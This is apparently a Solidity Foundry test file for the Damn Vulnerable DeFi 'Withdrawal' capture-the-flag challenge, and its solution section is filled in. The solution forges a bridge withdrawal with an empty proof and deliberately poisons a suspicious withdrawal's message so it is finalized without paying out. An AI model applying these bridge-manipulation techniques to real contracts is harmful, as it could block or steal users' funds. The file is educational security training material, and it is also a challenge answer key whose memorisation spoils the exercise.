// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {L1Gateway} from "../../src/withdrawal/L1Gateway.sol";
import {L1Forwarder} from "../../src/withdrawal/L1Forwarder.sol";
import {L2MessageStore} from "../../src/withdrawal/L2MessageStore.sol";
import {L2Handler} from "../../src/withdrawal/L2Handler.sol";
import {TokenBridge} from "../../src/withdrawal/TokenBridge.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";

contract WithdrawalChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");

    // Mock addresses of the bridge's L2 components
    address l2MessageStore = makeAddr("l2MessageStore");
    address l2TokenBridge = makeAddr("l2TokenBridge");
    address l2Handler = makeAddr("l2Handler");

    uint256 constant START_TIMESTAMP = 1718786915;
    uint256 constant INITIAL_BRIDGE_TOKEN_AMOUNT = 1_000_000e18;
    uint256 constant WITHDRAWALS_AMOUNT = 4;
    bytes32 constant WITHDRAWALS_ROOT = 0x4e0f53ae5c8d5bc5fd1a522b9f37edfd782d6f4c7d8e0df1391534c081233d9e;

    TokenBridge l1TokenBridge;
    DamnValuableToken token;
    L1Forwarder l1Forwarder;
    L1Gateway l1Gateway;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);

        // Start at some realistic timestamp
        vm.warp(START_TIMESTAMP);

        // Deploy token
        token = new DamnValuableToken();

        // Deploy and setup infra for message passing
        l1Gateway = new L1Gateway();
        l1Forwarder = new L1Forwarder(l1Gateway);
        l1Forwarder.setL2Handler(address(l2Handler));

        // Deploy token bridge on L1
        l1TokenBridge = new TokenBridge(token, l1Forwarder, l2TokenBridge);

        // Set bridge's token balance, manually updating the `totalDeposits` value (at slot 0)
        token.transfer(address(l1TokenBridge), INITIAL_BRIDGE_TOKEN_AMOUNT);
        vm.store(address(l1TokenBridge), 0, bytes32(INITIAL_BRIDGE_TOKEN_AMOUNT));

        // Set withdrawals root in L1 gateway
        l1Gateway.setRoot(WITHDRAWALS_ROOT);

        // Grant player the operator role
        l1Gateway.grantRoles(player, l1Gateway.OPERATOR_ROLE());

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(l1Forwarder.owner(), deployer);
        assertEq(address(l1Forwarder.gateway()), address(l1Gateway));

        assertEq(l1Gateway.owner(), deployer);
        assertEq(l1Gateway.rolesOf(player), l1Gateway.OPERATOR_ROLE());
        assertEq(l1Gateway.DELAY(), 7 days);
        assertEq(l1Gateway.root(), WITHDRAWALS_ROOT);

        assertEq(token.balanceOf(address(l1TokenBridge)), INITIAL_BRIDGE_TOKEN_AMOUNT);
        assertEq(l1TokenBridge.totalDeposits(), INITIAL_BRIDGE_TOKEN_AMOUNT);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_withdrawal() public checkSolvedByPlayer {
        // Warp past the 7-day delay
        vm.warp(START_TIMESTAMP + 8 days);

        bytes32[] memory proof = new bytes32[](0);

        // Inner l2Sender addresses extracted from withdrawals.json forwardMessage calldata
        address[4] memory senders = [
            address(0x328809Bc894f92807417D2dAD6b7C998c1aFdac6),
            address(0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e),
            address(0xea475d60c118d7058beF4bDd9c32bA51139a74e0),
            address(0x671d2ba5bF3C160A568Aae17dE26B51390d6BD5b)
        ];
        uint256[4] memory timestamps = [
            uint256(0x66729b63),
            uint256(0x66729b95),
            uint256(0x66729bea),
            uint256(0x66729c37)
        ];
        uint256[4] memory amounts = [
            uint256(10e18),
            uint256(10e18),
            uint256(0xd38be6051f27c2600000), // suspicious large withdrawal (999,000e18)
            uint256(10e18)
        ];

        // Step 1: Process the 3 legitimate withdrawals (W1, W2, W4) - skip W3
        for (uint256 i = 0; i < 4; i++) {
            if (i == 2) continue; // Skip W3 for now
            bytes memory innerMsg = abi.encodeWithSelector(
                TokenBridge.executeTokenWithdrawal.selector,
                senders[i],
                amounts[i]
            );
            bytes memory message = abi.encodeCall(
                L1Forwarder.forwardMessage,
                (i, senders[i], address(l1TokenBridge), innerMsg)
            );
            l1Gateway.finalizeWithdrawal(
                i,
                l2Handler,
                address(l1Forwarder),
                timestamps[i],
                message,
                proof
            );
        }

        // Step 2: Create a fake withdrawal to deplete totalDeposits below W3's amount (999,000e18)
        // After W1+W2+W4: totalDeposits = 999,970e18. Need < 999,000e18, so withdraw 1000e18.
        {
            address fakeReceiver = address(0xdead);
            uint256 fakeAmount = 1000e18;
            bytes memory fakeInnerMsg = abi.encodeWithSelector(
                TokenBridge.executeTokenWithdrawal.selector,
                fakeReceiver,
                fakeAmount
            );
            bytes memory fakeMessage = abi.encodeCall(
                L1Forwarder.forwardMessage,
                (uint256(100), fakeReceiver, address(l1TokenBridge), fakeInnerMsg)
            );
            l1Gateway.finalizeWithdrawal(
                100,
                l2Handler,
                address(l1Forwarder),
                timestamps[0],
                fakeMessage,
                proof
            );
        }

        // Step 3: Poison W3's messageId by processing W3's forwardMessage with a different outer nonce.
        // The inner call to TokenBridge will underflow (totalDeposits < 999,000e18), setting failedMessages = true.
        bytes memory w3InnerMsg = abi.encodeWithSelector(
            TokenBridge.executeTokenWithdrawal.selector,
            senders[2],
            amounts[2]
        );
        bytes memory w3Message = abi.encodeCall(
            L1Forwarder.forwardMessage,
            (uint256(2), senders[2], address(l1TokenBridge), w3InnerMsg)
        );
        l1Gateway.finalizeWithdrawal(
            101,
            l2Handler,
            address(l1Forwarder),
            timestamps[2],
            w3Message,
            proof
        );

        // Step 4: Finalize W3 with correct outer params.
        // forwardMessage will revert (failedMessages is true), gateway catches it, leaf is finalized without token transfer.
        l1Gateway.finalizeWithdrawal(
            2,
            l2Handler,
            address(l1Forwarder),
            timestamps[2],
            w3Message,
            proof
        );
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Token bridge still holds most tokens
        assertLt(token.balanceOf(address(l1TokenBridge)), INITIAL_BRIDGE_TOKEN_AMOUNT);
        assertGt(token.balanceOf(address(l1TokenBridge)), INITIAL_BRIDGE_TOKEN_AMOUNT * 99e18 / 100e18);

        // Player doesn't have tokens
        assertEq(token.balanceOf(player), 0);

        // All withdrawals in the given set (including the suspicious one) must have been marked as processed and finalized in the L1 gateway
        assertGe(l1Gateway.counter(), WITHDRAWALS_AMOUNT, "Not enough finalized withdrawals");
        assertTrue(
            l1Gateway.finalizedWithdrawals(hex"eaebef7f15fdaa66ecd4533eefea23a183ced29967ea67bc4219b0f1f8b0d3ba"),
            "First withdrawal not finalized"
        );
        assertTrue(
            l1Gateway.finalizedWithdrawals(hex"0b130175aeb6130c81839d7ad4f580cd18931caf177793cd3bab95b8cbb8de60"),
            "Second withdrawal not finalized"
        );
        assertTrue(
            l1Gateway.finalizedWithdrawals(hex"baee8dea6b24d327bc9fcd7ce867990427b9d6f48a92f4b331514ea688909015"),
            "Third withdrawal not finalized"
        );
        assertTrue(
            l1Gateway.finalizedWithdrawals(hex"9a8dbccb6171dc54bfcff6471f4194716688619305b6ededc54108ec35b39b09"),
            "Fourth withdrawal not finalized"
        );
    }
}
